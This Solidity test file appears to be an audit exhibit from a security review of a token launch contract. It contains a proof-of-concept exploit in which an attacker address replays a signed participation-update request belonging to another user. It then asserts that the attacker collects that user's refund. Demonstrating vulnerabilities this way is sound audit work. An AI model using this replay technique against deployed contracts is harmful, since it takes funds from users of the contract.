// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_666_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _victim(user1);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true})
        );
        vm.stopPrank();

        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: keccak256("newParticipation"),
            userId: bytes32(uint256(1)),
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        uint256 attackerBefore = currency.balanceOf(attacker);
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
        uint256 attackerAfter = currency.balanceOf(attacker);
        assertGt(attackerAfter, attackerBefore, "attacker should gain refund");
    }
}
